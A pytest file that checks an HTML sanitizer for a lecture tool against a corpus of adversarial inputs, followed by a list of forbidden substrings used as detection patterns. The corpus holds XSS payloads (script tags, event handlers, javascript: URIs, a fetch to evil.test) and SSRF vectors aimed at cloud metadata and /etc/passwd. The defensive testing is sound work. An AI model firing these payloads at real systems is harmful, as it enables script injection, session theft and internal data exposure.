"""Adversarial / property-ish tests for Nh3HTMLSanitizer (Phase 7)."""

from __future__ import annotations

import pytest

from lecture_helper.adapters.rendering.sanitizer import Nh3HTMLSanitizer

ADVERSARIAL_CORPUS: list[str] = [
    # Direct & obfuscated script injections
    '<script>alert("xss")</script>',
    '<ScRiPt type="text/javascript">fetch("https://evil.test")</ScRiPt>',
    "<scr<script>ipt>alert(1)</scr</script>ipt>",
    "<p>Safe</p><script>document.cookie</script>",
    # Event handler vectors across HTML & SVG
    '<div onclick="alert(1)" onmouseover="alert(2)">click</div>',
    '<svg onload="alert(1)"><circle cx="5" cy="5" r="4" onclick="evil()" /></svg>',
    '<details open ontoggle="alert(1)"><summary>x</summary></details>',
    '<a href="#ok" onfocus="alert(1)">link</a>',
    # Dangerous URI schemes & entity-encoded javascript:
    '<a href="javascript:alert(1)">js</a>',
    '<a href="JAVASCRIPT:alert(1)">JS</a>',
    '<a href="   javascript:alert(1)">padded</a>',
    '<a href="&#106;avascript:alert(1)">entity</a>',
    '<a href="vbscript:msgbox(1)">vb</a>',
    '<a href="data:text/html,<script>alert(1)</script>">data</a>',
    '<svg><a xlink:href="javascript:alert(1)"><text x="0" y="10">x</text></a></svg>',
    # External resource / WeasyPrint SSRF vectors
    '<img src="http://169.254.169.254/latest/meta-data/" onerror="alert(1)">',
    '<iframe src="https://evil.example/steal"></iframe>',
    '<object data="http://127.0.0.1:8080/admin"></object>',
    '<embed src="file:///etc/passwd">',
    '<link rel="stylesheet" href="https://evil.example/a.css">',
    "<style>@import url('https://evil.example/a.css'); body { background: url(http://x); }</style>",
    '<div style="background-image:url(http://169.254.169.254/)">styled</div>',
    '<svg><use href="http://evil.example/sprite.svg#x" /></svg>',
    '<svg><image href="file:///etc/passwd" /></svg>',
    # Form / meta / base tag hijacking
    '<base href="https://evil.example/">',
    '<meta http-equiv="refresh" content="0;url=https://evil.example/">',
    '<form action="https://evil.example/"><input name="secret"></form>',
]

FORBIDDEN_SUBSTRINGS: tuple[str, ...] = (
    "<script",
    "<iframe",
    "<object",
    "<embed",
    "<style",
    "<img",
    "<link",
    "<base",
    "<meta",
    "<form",
    "onload=",
    "onerror=",
    "onclick=",
    "onmouseover=",
    "onfocus=",
    "ontoggle=",
    "javascript:",
    "vbscript:",
    "xlink:href",
    "style=",
    "169.254.169.254",
    "file:///etc/passwd",
)


@pytest.mark.parametrize("payload", ADVERSARIAL_CORPUS)
def test_adversarial_payload_neutralized_and_idempotent(payload: str) -> None:
    sanitizer = Nh3HTMLSanitizer()
    cleaned = sanitizer.sanitize(payload)
    lowered = cleaned.lower()

    for forbidden in FORBIDDEN_SUBSTRINGS:
        assert forbidden not in lowered, f"forbidden token {forbidden!r} survived in {cleaned!r}"

    # Idempotence invariant: cleaning twice must equal cleaning once.
    assert sanitizer.sanitize(cleaned) == cleaned


def test_benign_semantic_svg_and_data_attrs_survive_alongside_attacks() -> None:
    sanitizer = Nh3HTMLSanitizer()
    mixed = (
        '<div class="callout key" data-lang-primary="en" onclick="evil()">'
        "<strong>Rule:</strong> Supply meets demand."
        "</div>"
        '<figure class="figure figure--diagram">'
        '<svg viewBox="0 0 100 100" onload="evil()">'
        '<path d="M10 90 L90 10" stroke="currentColor" />'
        "</svg>"
        "<figcaption>Curve</figcaption>"
        "</figure>"
        '<div data-widget="formula-calculator" data-formula="a+b"></div>'
        '<script>alert("xss")</script>'
    )

    cleaned = sanitizer.sanitize(mixed)
    assert 'class="callout key"' in cleaned
    assert 'data-lang-primary="en"' in cleaned
    assert 'viewBox="0 0 100 100"' in cleaned
    assert "<figcaption>Curve</figcaption>" in cleaned
    assert 'data-widget="formula-calculator"' in cleaned
    assert "onclick=" not in cleaned.lower()
    assert "onload=" not in cleaned.lower()
    assert "<script" not in cleaned.lower()
